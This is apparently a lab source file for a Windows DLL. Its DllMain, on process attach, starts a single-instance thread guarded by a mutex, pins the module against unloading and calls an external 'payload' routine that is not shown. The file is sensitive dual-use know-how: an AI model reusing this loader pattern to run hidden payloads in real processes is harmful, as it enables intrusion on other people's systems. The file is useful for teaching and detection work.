#include <windows.h>
#include "worker.h"
#include "config.h"

static HANDLE g_hLabThread = NULL;

static DWORD WINAPI LabThread(LPVOID lpParam) {
    HMODULE hModule = static_cast<HMODULE>(lpParam);
    HMODULE pinned = NULL;
    // Uses GetModuleHandleExA with the GET_MODULE_HANDLE_EX_FLAG_PIN flag to increment the reference count permanently. This prevents the process from accidentally unloading the DLL (via FreeLibrary) while LabThread is running.
    GetModuleHandleExA(
        GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_PIN,
        reinterpret_cast<LPCSTR>(&LabThread),
        &pinned);
    // Calls GetModuleFileNameA to retrieve the absolute filesystem path of the loaded DLL module
    char dllPath[MAX_PATH];
    if (GetModuleFileNameA(hModule, dllPath, MAX_PATH) == 0) {
        return 1;
    }
    // Calls RunWorker() (imported from worker.h) to execute the payload logic.
    RunWorker(hModule);
    // Returns 0 to indicate successful execution.
    return 0;
}

static void TryRunPayloadOnce(HMODULE hModule) {
    // Creates a new mutex with the name "Global\PayloadMutex".
    HANDLE hMutex = CreateMutexA(NULL, FALSE, PAYLOAD_MUTEX_NAME);
    // If the mutex creation fails or the mutex already exists, the function returns.
    if (!hMutex || GetLastError() == ERROR_ALREADY_EXISTS) {
        if (hMutex) CloseHandle(hMutex);
        return;
    }
    // Creates a new thread that will execute the payload logic.
    g_hLabThread = CreateThread(NULL, 0, LabThread, hModule, 0, NULL);
    if (!g_hLabThread) {
        CloseHandle(hMutex);
        return;
    }
}


BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)hModule;
    if (reason == DLL_PROCESS_ATTACH) {
        // DisableThreadLibraryCalls to prevent the OS from sending unnecessary DLL_THREAD_ATTACH and DLL_THREAD_DETACH notifications
        DisableThreadLibraryCalls(hModule);
        // Calls TryRunPayloadOnce(hModule) to attempt to run the payload logic.
        TryRunPayloadOnce(hModule);
    }
    return TRUE;
}